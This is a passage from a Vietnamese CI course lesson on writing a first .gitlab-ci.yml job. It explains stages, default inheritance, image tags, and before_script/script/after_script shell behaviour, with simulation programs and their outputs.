  <span class="lc-body"><span class="lc-title">GitLab — Pipeline editor</span><span class="lc-sub">The Edit, Visualize, Validate and Full configuration tabs.</span></span>
</a>
<a class="link-card" href="https://about.codecov.io/security-update/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡</span>
  <span class="lc-body"><span class="lc-title">Codecov — Security update 2021</span><span class="lc-sub">Why a downloaded script in CI is a supply chain.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 6 · Bài 6.2 · .gitlab-ci.yml</span>
<h2>Một job GitLab chỉ là một cái ảnh, vài lệnh shell và một mã thoát</h2>
<p class="lead">Bài này trả lời: viết một <code>.gitlab-ci.yml</code> thế nào để job đầu tiên chạy được <code>npm ci</code> và test, và vì sao nó chạy đúng như vậy. Học xong bạn đọc được <code>default</code>, <code>image</code>, <code>script</code>, <code>before_script</code>, <code>after_script</code>, và kiểm được tệp trước khi push.</p>

<p>Tình huống tuần đầu thực tập ở dự án outsourcing: mentor đưa bạn một repo Node trên GitLab và bảo "thêm job chạy test, đừng làm hỏng pipeline đang có". Muốn làm được, bạn phải biết ba điều: job lấy máy ở đâu ra, lệnh chạy trong shell nào, và cái gì làm job đỏ.</p>

<div class="callout ok"><p>↪ Đã học ở <a href="/courses/github-actions/learn?lessonSlug=ga-1-1-la-yaml">GitHub Actions 1.1 — Nó là YAML, và bẫy nằm ở đó</a> và <a href="/courses/github-actions/learn?lessonSlug=ga-2-4-buoc-ma-thoat">2.4 — Bước, mã thoát</a>: YAML (kiểu tệp cấu hình thụt lề) đoán kiểu dữ liệu theo cách bạn viết, và một lệnh trả mã thoát (con số báo thành hay bại) khác 0 thì làm đỏ.</p></div>
<p><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-1-neu-da-hoc-gha">Bài 6.1</a> đã đặt GitLab CI cạnh GitHub Actions. Bài này đi vào từng khoá của chính tệp <code>.gitlab-ci.yml</code>.</p>

<p>Cần có sẵn: project <code>labflow</code> trên GitLab.com, runner gắn tag <code>jgc-lab</code>, thư mục <code>jgc-lab</code> đã cài <code>js-yaml</code> (dựng ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">bài 0.1</a>), và Node 22 trở lên.</p>

<h3>Liên tưởng: tờ phiếu việc cho công nhân thời vụ</h3>
<p>Mỗi <strong>job</strong> (công việc) là một tờ phiếu. Phiếu ghi: cần bộ đồ nghề nào (<code>image</code>, ảnh container, tức khuôn máy đã cài sẵn công cụ), làm gì trước (<code>before_script</code>), việc chính (<code>script</code>), dọn dẹp gì sau (<code>after_script</code>). <strong>runner</strong> (chương trình nhận việc) là công nhân thời vụ đọc phiếu rồi làm. Làm xong họ chỉ báo một điều: xong hay hỏng.</p>
<p>Còn <code>default</code> (mặc định) là nội quy chung dán ở cửa xưởng. Phiếu nào không ghi mục đó thì theo nội quy. Phiếu nào ghi riêng thì theo phiếu.</p>

<h3>Bản đồ một tệp .gitlab-ci.yml</h3>
<p>Tệp nằm ở gốc repo. Khoá cấp ngoài cùng chia làm hai loại: <strong>khoá toàn cục</strong> (cấu hình cho cả pipeline, tức một lần chạy cả dây chuyền) và <strong>tên job</strong>. Không có khoá cha <code>jobs:</code>.</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">stages</span><span class="lz-v">Danh sách chặng, theo thứ tự. Không khai thì là .pre, build, test, deploy, .post.</span></div>
<div class="lz-layer"><span class="lz-k">default</span><span class="lz-v">Giá trị mặc định cho mọi job: image, tags, before_script, after_script, cache, services, artifacts, retry…</span></div>
<div class="lz-layer"><span class="lz-k">variables · include · workflow</span><span class="lz-v">Biến chung; kéo thêm cấu hình; quyết định có tạo pipeline không.</span></div>
<div class="lz-layer"><span class="lz-k">test, smoke, … (job)</span><span class="lz-v">Mọi khoá còn lại. Job thường bắt buộc có script (job trigger thì dùng trigger).</span></div>
<div class="lz-layer"><span class="lz-k">.ten-bat-dau-bang-cham</span><span class="lz-v">Job ẩn: GitLab không chạy nó, dùng làm khuôn để chép lại (bài 7.3).</span></div>
</div>
<p><strong>Stage chạy thế nào.</strong> <code>stages</code> quyết định thứ tự các chặng, còn mỗi job ghi <code>stage:</code> để chọn chặng của mình. Ví dụ giả định: <code>stages: [test, deploy]</code>, hai job <code>lint</code> và <code>unit</code> ở chặng <code>test</code>, job <code>len-may</code> ở chặng <code>deploy</code>:</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">stage test</span><span class="lz-t">lint và unit</span><span class="lz-d">Cùng chặng nên có thể chạy song song, nếu runner còn chỗ. Runner đặt concurrent = 1 (số job tối đa cùng lúc) và là runner duy nhất thì hai job chạy lần lượt.</span></div>
<div class="lz-step"><span class="lz-k">cửa giữa hai chặng</span><span class="lz-t">mọi job trước phải xong và thành công</span><span class="lz-d">lint hỏng thì unit vẫn chạy tiếp, nhưng mặc định len-may không khởi động.</span></div>
<div class="lz-step"><span class="lz-k">stage deploy</span><span class="lz-t">len-may</span><span class="lz-d">Chỉ bắt đầu khi đã qua cửa.</span></div>
</div>
<p>Đó là mặc định, có ngoại lệ. Job hỏng mà khai <code>allow_failure: true</code> (được phép hỏng) thì không chặn chặng sau. Job khai <code>when</code> hoặc <code>rules</code> khác có thể theo luật khác, ví dụ <code>when: always</code> chạy cả khi chặng trước đỏ. Còn <code>needs</code> cho một job bỏ qua thứ tự chặng, bắt đầu ngay khi những job nó cần đã xong (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-1-needs-dag">bài 7.1</a>).</p>

<p>Vài luật đặt tên đáng nhớ:</p>
<ul>
<li>Không đặt tên job là <code>image</code>, <code>services</code>, <code>stages</code>, <code>before_script</code>, <code>after_script</code>, <code>variables</code>, <code>cache</code>, <code>include</code>. Đó là tên đã có nghĩa riêng.</li>
<li>Tên job tối đa 255 ký tự.</li>
<li>Hai job trùng tên trong một tệp: theo tài liệu, chỉ một job được đưa vào pipeline và khó đoán là job nào.</li>
<li>Pipeline chỉ có job ở <code>.pre</code> hoặc <code>.post</code> thì không chạy. Phải có ít nhất một job ở chặng khác.</li>
</ul>

<h3>Job đầu tiên: npm ci cần lockfile</h3>
<p><code>npm ci</code> là lệnh cài phụ thuộc dành cho CI: cài <em>đúng</em> theo <strong>lockfile</strong> (tệp <code>package-lock.json</code> ghi chính xác phiên bản từng gói). <code>npm install</code> thì được phép sửa lockfile. Trong CI, bạn muốn "đúng như đã review", nên dùng <code>npm ci</code>.</p>
<p>Repo LabFlow ở bài 0.1 chưa có phụ thuộc nào và chưa có lockfile. Nếu viết ngay <code>npm ci</code>, job sẽ đỏ. Đừng tin lời, hãy xem chương trình <code>01-npm-ci.mjs</code> (chạy <code>npm ci</code> thật trong thư mục tạm, không tải gì từ mạng; Windows thì chạy trong WSL, môi trường Linux trên Windows):</p>
<pre><code class="language-javascript">// CHẠY THẬT npm ci trong thư mục tạm, --offline, không có gói nào tải từ mạng.
import fs from 'node:fs';
import path from 'node:path';
import { spawnSync, execFileSync } from 'node:child_process';

const goc = fs.mkdtempSync(path.join(process.cwd(), 'tam-npm-'));
const ghi = (tep, du) =&gt; fs.writeFileSync(path.join(goc, tep), JSON.stringify(du, null, 2) + '&#92;n');
const goi = { name: 'labflow', version: '0.1.0', private: true };
const khoa = { name: 'labflow', version: '0.1.0', lockfileVersion: 3, requires: true,
  packages: { '': { name: 'labflow', version: '0.1.0' } } };

function chay(tieuDe) {
  const r = spawnSync('npm', ['ci', '--offline', '--no-audit', '--no-fund', '--cache', '.npm'],
    { cwd: goc, encoding: 'utf8' });
  console.log(&#96;== &#36;{tieuDe}&#96;);
  const dong = (r.stdout + r.stderr).split('&#92;n')
    .filter((d) =&gt; d &amp;&amp; !/log of this run|_logs/.test(d));
  console.log(dong.slice(0, 5).join('&#92;n'));
  console.log(&#96;mã thoát: &#36;{r.status}&#96;);
}

try {
  console.log(&#96;npm &#36;{execFileSync('npm', ['-v'], { encoding: 'utf8' }).trim()}&#96;);
  ghi('package.json', goi);
  chay('1. repo KHÔNG có package-lock.json');

  ghi('package-lock.json', khoa);
  fs.mkdirSync(path.join(goc, 'node_modules/rac-cu'), { recursive: true });
  chay('2. có lockfile khớp, còn sót node_modules/rac-cu');
  console.log(&#96;node_modules/rac-cu còn không: &#36;{fs.existsSync(path.join(goc, 'node_modules/rac-cu'))}&#96;);

  fs.mkdirSync(path.join(goc, 'thu-vien'));
  ghi('thu-vien/package.json', { name: 'thu-vien', version: '1.0.0' });
  ghi('package.json', { ...goi, dependencies: { 'thu-vien': 'file:./thu-vien' } });
  chay('3. thêm phụ thuộc vào package.json mà quên cập nhật lockfile');
} finally {
  fs.rmSync(goc, { recursive: true, force: true });
}</code></pre>
<p>Output đo trên máy soạn (macOS arm64, Node 26.8.1) — máy bạn sẽ khác số phiên bản và thời gian:</p>
<div class="out">npm 11.19.0
== 1. repo KHÔNG có package-lock.json
npm error code EUSAGE
npm error
npm error The &#96;npm ci&#96; command can only install with an existing package-lock.json or
npm error npm-shrinkwrap.json with lockfileVersion &gt;= 1. Run an install with npm@5 or
npm error later to generate a package-lock.json file, then try again.
mã thoát: 1
== 2. có lockfile khớp, còn sót node_modules/rac-cu
up to date in 129ms
mã thoát: 0
node_modules/rac-cu còn không: false
== 3. thêm phụ thuộc vào package.json mà quên cập nhật lockfile
npm error code EUSAGE
npm error
npm error &#96;npm ci&#96; can only install packages when your package.json and package-lock.json or npm-shrinkwrap.json are in sync. Please update your lock file with &#96;npm install&#96; before continuing.
npm error
npm error Missing: thu-vien@1.0.0 from lock file
mã thoát: 1</div>
<p>Ba điều đọc ra được. Thiếu lockfile thì <code>npm ci</code> dừng ngay. Có lockfile thì nó xoá <code>node_modules</code> cũ (thư mục <code>rac-cu</code> biến mất). Và lockfile lệch <code>package.json</code> thì nó từ chối chứ không tự sửa. Cả ba đều là "đỏ sớm", đúng thứ ta muốn.</p>
<p>Vậy trên máy bạn, tạo lockfile và commit nó:</p>
<pre><code class="language-bash">cd jgc-lab/labflow
git switch -c thu-6-2
npm install --package-lock-only     <span class="tok-comment"># chỉ ghi package-lock.json</span>
git add package-lock.json
git commit -m "chore: them lockfile cho npm ci"</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không được phép chạy npm install) — trên máy bạn, cần thấy:</strong> một tệp <code>package-lock.json</code> mới ở gốc repo và <code>git status</code> sạch sau khi commit. <strong>Đạt khi:</strong> <code>npm ci</code> chạy ở máy bạn thoát mã 0.</p></div>

<p>Bây giờ đến tệp CI. Thay toàn bộ <code>.gitlab-ci.yml</code> bằng:</p>
<pre><code class="language-yaml">stages: [test, smoke]

default:
  image: node:22
  tags: [jgc-lab]
  before_script:
    - node --version
    - npm --version

variables:
  PORT: "3000"

test:
  stage: test
  script:
    - npm ci
    - npm test
  after_script:
    - echo "job $CI_JOB_NAME ket thuc, trang thai $CI_JOB_STATUS"

smoke:
  stage: smoke
  script:
    - ./ci/smoke.sh</code></pre>
<p>Đọc từ trên xuống: <code>stages</code> khai hai chặng, nên <code>smoke</code> chỉ chạy sau khi <code>test</code> xanh. <code>default</code> bảo mọi job dùng ảnh <code>node:22</code>, chỉ chạy trên runner có tag (nhãn chọn runner) <code>jgc-lab</code>, và in phiên bản Node, npm trước khi làm. <code>variables</code> khai biến chung: mỗi biến thành một biến môi trường trong mọi job, ở đây <code>smoke.sh</code> đọc <code>PORT</code> để biết cho app nghe cổng nào. Job <code>test</code> cài rồi test; <code>after_script</code> của nó in một dòng dùng hai biến mà bạn không hề khai. Biến tên bắt đầu bằng <code>CI_</code> ở đây là do GitLab tự đặt sẵn: <code>$CI_JOB_NAME</code> là tên job (<code>test</code>), <code>$CI_JOB_STATUS</code> là trạng thái của job (ví dụ <code>success</code> hay <code>failed</code>). Job <code>smoke</code> (thử khói: bật app lên gọi vài đường dẫn xem còn sống không) gọi script đã có từ bài 0.1.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">runner nhận job</span><span class="lz-d">Khớp tag jgc-lab. Job ở trạng thái pending (chờ) cho tới lúc này.</span></div>
<div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">tạo container</span><span class="lz-d">Kéo ảnh node:22, mở một container mới cho riêng job này.</span></div>
<div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">lấy mã</span><span class="lz-d">Tải repo đúng commit, và artifact (tệp kết quả) của chặng trước nếu có.</span></div>
<div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">before_script + script</span><span class="lz-d">Nối thành một kịch bản. Lệnh đầu tiên hỏng thì dừng, job đỏ.</span></div>
<div class="lz-step"><span class="lz-k">Bước 5</span><span class="lz-t">after_script, rồi báo cáo</span><span class="lz-d">Shell mới để dọn dẹp. Container bị bỏ, log gửi về GitLab.</span></div>
</div>
<p><strong>Mỗi job một container mới</strong> (với executor docker, tức cách runner chạy job bằng container). Thứ <code>npm ci</code> cài ở job <code>test</code> không còn ở job <code>smoke</code>. LabFlow không có phụ thuộc nên <code>smoke</code> chạy được ngay. Dự án thật thì mỗi job cần phụ thuộc phải cài lại, hoặc dùng cache và artifact (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-2-cache-artifacts">bài 7.2</a>).</p>

<p>Trước khi đẩy lên, kiểm xem chính các lệnh đó có chạy không. Chương trình <code>06-labflow.mjs</code> của máy soạn đọc tệp trên, rồi chạy <code>before_script + script</code> của từng job bằng bash trên một bản sao LabFlow (không container, không runner, cổng đổi thành 20410):</p>
<div class="out">== job test (lệnh của before_script + script)
v26.8.1
11.19.0
up to date in 174ms
&gt; labflow@0.1.0 test
&gt; node --test
✔ hai lịch chồng giờ thì trùng (0.420166ms)
✔ lịch nối đuôi nhau thì không trùng (0.0765ms)
ℹ tests 2
ℹ suites 0
ℹ pass 2
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 83.935792
mã thoát: 0
== job smoke (lệnh của before_script + script)
v26.8.1
11.19.0
200 /health
200 /api/phong
200 /api/trung?phong=A1&amp;tu=8&amp;den=10
SMOKE OK
curl: (7) Failed to connect to 127.0.0.1 port 20410 after 0 ms: Couldn't connect to server
mã thoát: 0</div>
<p>Hai job đều thoát mã 0. Dòng <code>curl: (7) Failed to connect</code> nằm <em>sau</em> <code>SMOKE OK</code>, nhưng đó không phải thứ tự xảy ra. Chương trình in hết <strong>stdout</strong> (luồng kết quả thường) rồi mới tới <strong>stderr</strong> (luồng báo lỗi), bằng <code>r.stdout + r.stderr</code>, nên dòng này bị dồn xuống cuối. Thực tế nó xảy ra <em>trước</em> ba dòng <code>200</code>:</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1</span><span class="lz-t">bật app</span><span class="lz-d">smoke.sh chạy node ở nền; app chưa kịp nghe cổng.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">hỏi thử, bị từ chối</span><span class="lz-d">curl ghi "(7) Failed to connect" ra stderr rồi tự thử lại.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">app đã nghe</span><span class="lz-d">Ba đường dẫn trả 200, in ra stdout, rồi SMOKE OK.</span></div>
</div>
<p>Dòng đó không làm job đỏ. Đọc log CI phải nhìn mã thoát, đừng chỉ nhìn chữ "Failed".</p>
<p>Muốn thử sát hơn, chạy trong đúng ảnh <code>node:22</code> trên một bản clone tạm:</p>
<pre><code class="language-bash">d="$(mktemp -d)"
git clone -q . "$d"                 <span class="tok-comment"># chỉ gồm thứ đã commit, giống runner</span>
docker run --rm -v "$d":/app -w /app node:22 &#92;
  bash -eo pipefail -c 'node --version; npm ci; npm test; ./ci/smoke.sh'</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không được dùng Docker) — trên máy bạn, cần thấy:</strong> phiên bản Node dòng 22, <code>npm ci</code> không lỗi, hai test đạt, dòng <code>SMOKE OK</code>. <strong>Đạt khi:</strong> lệnh <code>echo $?</code> ngay sau đó in 0. Đây vẫn chỉ là mô phỏng gần đúng: runner còn đặt thêm biến và cách lấy mã riêng.</p></div>
<p>Lệnh trên đã đưa tệp CI vào chưa? Chưa. Chép tệp, commit rồi push:</p>
<pre><code class="language-bash">git add .gitlab-ci.yml
git commit -m "ci: job test chay npm ci"
git push origin thu-6-2</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có GitLab Runner) — trên máy bạn, cần thấy:</strong> ở Build → Pipelines có pipeline mới gồm hai cột <code>test</code> và <code>smoke</code>; log job <code>test</code> có bước dùng ảnh <code>node:22</code>, rồi phiên bản Node, rồi <code>npm ci</code>, rồi kết quả test; dòng cuối của <code>after_script</code> nêu tên job và trạng thái <code>success</code>. <strong>Đạt khi:</strong> cả hai job xanh. Job kẹt <em>pending</em> thì kiểm tag và trạng thái runner.</p></div>

<h3>image: bộ đồ nghề của job</h3>
<p><code>image</code> nói runner tạo container từ ảnh nào. Nó có tác dụng với executor chạy bằng container (Docker, Kubernetes). Executor <code>shell</code> chạy thẳng trên máy, nên ảnh không được dùng (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-3-runner">bài 6.3</a>). Job không khai <code>image</code> thì runner dùng ảnh mặc định mà bạn đặt lúc đăng ký (ở bài 0.1 là <code>node:22</code>), còn trên runner của người khác thì bạn không biết trước.</p>
<table>
<thead><tr><th>Cách viết</th><th>Ý nghĩa</th><th>Dùng khi</th></tr></thead>
<tbody>
<tr><td><code>image: node</code></td><td>Tag <code>latest</code>, đổi lúc nào không biết</td><td>Tránh</td></tr>
<tr><td><code>image: node:22</code></td><td>Dòng 22, bản vá bên trong vẫn thay đổi</td><td>Mức bình thường cho CI</td></tr>
<tr><td><code>image: node:22@sha256:…</code></td><td>Digest (mã băm của nội dung ảnh): đúng một ảnh, mãi mãi</td><td>Job có bí mật, build phát hành</td></tr>
<tr><td><code>image:</code> + <code>name:</code> + <code>entrypoint: [""]</code></td><td>Xoá lệnh khởi động sẵn của ảnh</td><td>Ảnh "đóng gói một công cụ" không cho runner mở shell</td></tr>
</tbody>
</table>
<p>Vì sao tag trôi được còn digest thì không đã dạy ở <a href="/courses/docker/learn?lessonSlug=dk-3-2-tag-digest">Docker 3.2</a>. Một điều kiện hay bị quên: theo tài liệu, ảnh dùng cho job phải có <code>sh</code> hoặc <code>bash</code>, và <code>grep</code>. Ảnh quá tối giản (kiểu không có shell) sẽ không chạy được <code>script</code>. Và lệnh bạn gọi phải có trong ảnh: <code>smoke.sh</code> cần <code>curl</code>, đổi sang một ảnh gọn hơn thì có thể mất nó.</p>

<h3>default: ghi một lần, job ghi riêng thì THAY cả khoá</h3>
<p>Quy tắc quan trọng nhất của bài: <strong>default không trộn với job</strong>. Job đã khai khoá nào thì khoá đó của default bị bỏ hẳn. Danh sách lệnh cũng không được nối thêm. Tệp ví dụ <code>vi-du-default.yml</code> có bốn job, mỗi job một kiểu:</p>
<pre><code class="language-yaml">default:
  image: node:22
  tags: [jgc-lab]
  before_script:
    - npm ci
  after_script:
    - echo "xong"

test:
  script:
    - npm test

lint:
  before_script:
    - node --version
  script:
    - node --check src/server.mjs

kiem-shell:
  image: koalaman/shellcheck-alpine:v0.11.0
  before_script: []
  script:
    - shellcheck ci/*.sh

thong-bao:
  inherit:
    default: [tags]
  image: alpine:3.22
  script:
    - echo "pipeline da chay"</code></pre>
<p>Chương trình <code>02-gop-default.mjs</code> mô phỏng quy tắc đó và in ra cấu hình cuối cùng của từng job:</p>
<pre><code class="language-javascript">// MÔ PHỎNG: sau khi áp "default", mỗi job thật sự có cấu hình gì.
// Dùng: node 02-gop-default.mjs &lt;tệp .gitlab-ci.yml&gt;
import fs from 'node:fs';
import yaml from 'js-yaml';

const tep = process.argv[2] ?? 'vi-du-default.yml';
const y = yaml.load(fs.readFileSync(tep, 'utf8'));
console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml (default, inherit:default)');

const toanCuc = ['stages', 'default', 'variables', 'include', 'workflow'];
const khoa = ['image', 'tags', 'before_script', 'after_script'];
const macDinh = y.default ?? {};

for (const [ten, job] of Object.entries(y)) {
  if (toanCuc.includes(ten) || ten.startsWith('.')) continue; // job ẩn không chạy
  const thua = job.inherit?.default ?? true;
  console.log(&#96;job &#36;{ten}&#96;);
  for (const k of khoa) {
    let giaTri;
    let tu;
    if (k in job) {
      [giaTri, tu] = [job[k], 'của job']; // job khai thì THAY cả khoá, không ghép
    } else if (k in macDinh &amp;&amp; (thua === true || (Array.isArray(thua) &amp;&amp; thua.includes(k)))) {
      [giaTri, tu] = [macDinh[k], 'từ default'];
    } else {
      [giaTri, tu] = [undefined, 'không có'];
    }
    console.log(&#96;  &#36;{k.padEnd(13)} &#36;{JSON.stringify(giaTri) ?? '-'}  (&#36;{tu})&#96;);
  }
}</code></pre>
<pre><code class="language-bash">node 02-gop-default.mjs vi-du-default.yml</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml (default, inherit:default)
job test
  image         "node:22"  (từ default)
  tags          ["jgc-lab"]  (từ default)
  before_script ["npm ci"]  (từ default)
  after_script  ["echo &#92;"xong&#92;""]  (từ default)
job lint
  image         "node:22"  (từ default)
  tags          ["jgc-lab"]  (từ default)
  before_script ["node --version"]  (của job)
  after_script  ["echo &#92;"xong&#92;""]  (từ default)
job kiem-shell
  image         "koalaman/shellcheck-alpine:v0.11.0"  (của job)
  tags          ["jgc-lab"]  (từ default)
  before_script []  (của job)
  after_script  ["echo &#92;"xong&#92;""]  (từ default)
job thong-bao
  image         "alpine:3.22"  (của job)
  tags          ["jgc-lab"]  (từ default)
  before_script -  (không có)
  after_script  -  (không có)</div>
<ul>
<li><code>test</code>: không khai gì, nhận cả bốn từ default.</li>
<li><code>lint</code>: khai <code>before_script</code> riêng, nên <code>npm ci</code> <strong>biến mất</strong>. Ảnh và <code>after_script</code> vẫn thừa hưởng.</li>
<li><code>kiem-shell</code>: <code>before_script: []</code> (danh sách rỗng) là cách tắt phần chuẩn bị, vì ảnh shellcheck không có npm.</li>
<li><code>thong-bao</code>: <code>inherit: default: [tags]</code> chỉ lấy <code>tags</code>. Viết <code>inherit: default: false</code> là không lấy gì, kể cả tag, và job có thể kẹt pending trên runner chỉ nhận job có tag.</li>
</ul>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — "thêm một dòng before_script cho job, nó chạy sau before_script chung".</strong> Sai. Nó thay hẳn. Triệu chứng thật hay gặp: job vừa thêm một lệnh chuẩn bị thì đỏ vì thiếu <code>node_modules</code>. Cách tránh: chép đủ các lệnh chung vào job, hoặc để lệnh chung trong một khuôn rồi <em>chèn</em> nó vào danh sách của job bằng <code>!reference</code> (như ví dụ ngay dưới), và xem tab Full configuration trước khi push.</p></div>
<p><code>.chuan-bi</code> là job ẩn giữ lệnh chung. Dòng <code>!reference [.chuan-bi, before_script]</code> nghĩa là "đặt vào đây danh sách <code>before_script</code> của <code>.chuan-bi</code>":</p>
<pre><code class="language-yaml">.chuan-bi:
  before_script:
    - npm ci

lint:
  before_script:
    - !reference [.chuan-bi, before_script]
    - node --version
  script:
    - node --check src/server.mjs</code></pre>
<p>Job <code>lint</code> chạy <code>npm ci</code>, rồi <code>node --version</code>, rồi <code>script</code>. Anchor của YAML (đặt nhãn bằng <code>&amp;</code>, gọi lại bằng <code>*</code>) cũng chèn được như vậy, nhưng chỉ trong cùng một tệp; <code>!reference</code> dùng được cả với tệp kéo vào bằng <code>include</code>.</p>
<div class="callout warn"><p><strong><code>extends</code> không giải được bẫy này.</strong> <code>extends</code> (job kế thừa từ khuôn) gộp <em>map</em> (các cặp khoá: giá trị, như <code>variables</code>) nhưng thay nguyên <em>mảng</em> (danh sách, như <code>before_script</code>). Job vừa <code>extends: .chuan-bi</code> vừa khai <code>before_script</code> riêng vẫn mất <code>npm ci</code>. Học kỹ ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-3-tai-su-dung">bài 7.3</a>.</p></div>
<p>Bạn sẽ gặp tệp cũ viết <code>image:</code>, <code>before_script:</code>, <code>cache:</code> ngay cấp ngoài cùng, không nằm trong <code>default</code>. Tài liệu đánh dấu cách đó là <em>deprecated</em> (lỗi thời, còn chạy nhưng không nên viết mới). Khi sửa pipeline đỏ, đừng tiện tay dọn nó trong cùng merge request.</p>

<h3>before_script, script, after_script: hai shell, không phải ba</h3>
<p><code>before_script</code> và <code>script</code> được nối lại và chạy trong <em>một</em> shell (trình đọc lệnh). Biến bạn <code>export</code> hay thư mục bạn <code>cd</code> vào vẫn còn. <code>after_script</code> chạy trong một shell <em>mới</em>. Chương trình <code>03-shell.mjs</code> mô phỏng bốn tình huống bằng bash thật:</p>
<pre><code class="language-javascript">// MÔ PHỎNG vòng đời một job bằng bash THẬT trên máy: before_script + script chung một
// shell, after_script là shell mới. KHÔNG phải GitLab Runner.
import { spawnSync } from 'node:child_process';

console.log('MÔ PHỎNG (không phải GitLab Runner thật) — quy tắc theo docs.gitlab.com/ci/yaml/script');

const bash = (lenh, bien = {}) =&gt; spawnSync('bash', ['-eo', 'pipefail', '-c', lenh.join('&#92;n')],
  { encoding: 'utf8', env: { PATH: process.env.PATH, ...bien } });
const in_ = (r) =&gt; { for (const d of (r.stdout + r.stderr).trim().split('&#92;n')) if (d) console.log(&#96;  | &#36;{d}&#96;); };

function job(ten, { before_script, script, after_script }) {
  console.log(&#96;== &#36;{ten}&#96;);
  const chinh = bash([...before_script, ...script]);
  in_(chinh);
  const trangThai = chinh.status === 0 ? 'success' : 'failed';
  const sau = bash(after_script, { CI_JOB_STATUS: trangThai });
  in_(sau);
  console.log(&#96;  after_script thoát &#36;{sau.status}; kết quả job: &#36;{trangThai}&#96;);
}

const chung = {
  before_script: ['export APP=labflow', 'echo "before: chuan bi $APP"'],
  script: ['echo "script: test $APP"', 'echo "script: xong"'],
  after_script: ['echo "after: APP=[&#36;{APP:-}] trang thai=$CI_JOB_STATUS"'],
};
job('1. mọi lệnh đều ổn', chung);
job('2. một lệnh trong script hỏng', { ...chung,
  script: ['echo "script: bat dau"', 'false', 'echo "dong nay khong bao gio in"'] });
job('3. before_script hỏng', { ...chung, before_script: ['echo "before: bat dau"', 'false'] });
job('4. after_script tự hỏng', { ...chung, after_script: ['echo "after: don dep"', 'false'] });</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab Runner thật) — quy tắc theo docs.gitlab.com/ci/yaml/script
== 1. mọi lệnh đều ổn
  | before: chuan bi labflow
  | script: test labflow
  | script: xong
  | after: APP=[] trang thai=success
  after_script thoát 0; kết quả job: success
== 2. một lệnh trong script hỏng
  | before: chuan bi labflow
  | script: bat dau
  | after: APP=[] trang thai=failed
  after_script thoát 0; kết quả job: failed
== 3. before_script hỏng
  | before: bat dau
  | after: APP=[] trang thai=failed
  after_script thoát 0; kết quả job: failed
== 4. after_script tự hỏng
  | before: chuan bi labflow
  | script: test labflow
  | script: xong
  | after: don dep
  after_script thoát 1; kết quả job: success</div>
<p>Đọc bốn khối:</p>
<ul>
<li>Khối 1: <code>after_script</code> in <code>APP=[]</code>. Biến export ở trên không đi theo.</li>
<li>Khối 2: <code>false</code> làm dừng ngay, dòng sau không in; <code>after_script</code> vẫn chạy và thấy <code>failed</code>.</li>
<li>Khối 3: <code>before_script</code> hỏng thì <code>script</code> không chạy chút nào, vì cùng một shell đã dừng.</li>
<li>Khối 4: <code>after_script</code> hỏng nhưng job vẫn <code>success</code>.</li>
</ul>
<p>Biến <code>$CI_JOB_STATUS</code> nhận <code>success</code>, <code>failed</code> hoặc <code>canceled</code>, dùng trong <code>after_script</code>. Mô phỏng bỏ qua huỷ job và hết giờ. Theo tài liệu thật:</p>
<table>
<thead><tr><th>Chuyện xảy ra</th><th>after_script có chạy?</th></tr></thead>
<tbody>
<tr><td>script thành công</td><td>Có</td></tr>
<tr><td>script hỏng (lỗi loại <code>script_failure</code>)</td><td>Có</td></tr>
<tr><td>Người dùng huỷ khi before_script/script đang chạy</td><td>Có (huỷ cưỡng bức, tức force cancel, thì không)</td></tr>
<tr><td>Job quá giờ (timeout)</td><td>Mặc định không</td></tr>
<tr><td>Hỏng vì loại khác (vd lỗi của hệ thống runner)</td><td>Không</td></tr>
</tbody>
</table>
<p><code>after_script</code> có hạn giờ riêng, mặc định 5 phút, đổi bằng biến <code>RUNNER_AFTER_SCRIPT_TIMEOUT</code>. Muốn nó còn chạy khi job quá giờ, tài liệu bảo đặt <code>RUNNER_SCRIPT_TIMEOUT</code> nhỏ hơn thời hạn của job. Thời hạn job mặc định của project là 60 phút.</p>
<div class="callout danger"><p><strong>Đừng đặt việc sống còn trong after_script.</strong> Rollback (quay về bản cũ), nhả khoá, xoá tài nguyên tính tiền: nó có thể không chạy, và có hỏng cũng không làm đỏ job. Hãy coi nó là chỗ dọn dẹp "được thì tốt" và in thêm thông tin gỡ lỗi.</p></div>

<h3>Bẫy YAML trong script: dấu hai chấm biến lệnh thành thứ khác</h3>
<p>Mỗi phần tử của <code>script</code> phải là một chuỗi chữ. Nhưng YAML hiểu <code>": "</code> (hai chấm rồi dấu cách) là "khoá: giá trị". Tệp <code>bay-yaml.yml</code>:</p>
<pre><code class="language-yaml">vi-du:
  script:
    - echo "Status: ok"
    - echo Status: ok
    - 'echo "Status: ok"'
    - echo xong # dong chu thich
    - |
      echo "dong 1"
      echo "dong 2"
    - &gt;
      echo "mot cau
      viet thanh hai dong"</code></pre>
<pre><code class="language-javascript">// CHẠY THẬT js-yaml: trình đọc YAML thấy gì trong từng phần tử của script.
import fs from 'node:fs';
import yaml from 'js-yaml';

const y = yaml.load(fs.readFileSync('bay-yaml.yml', 'utf8'));
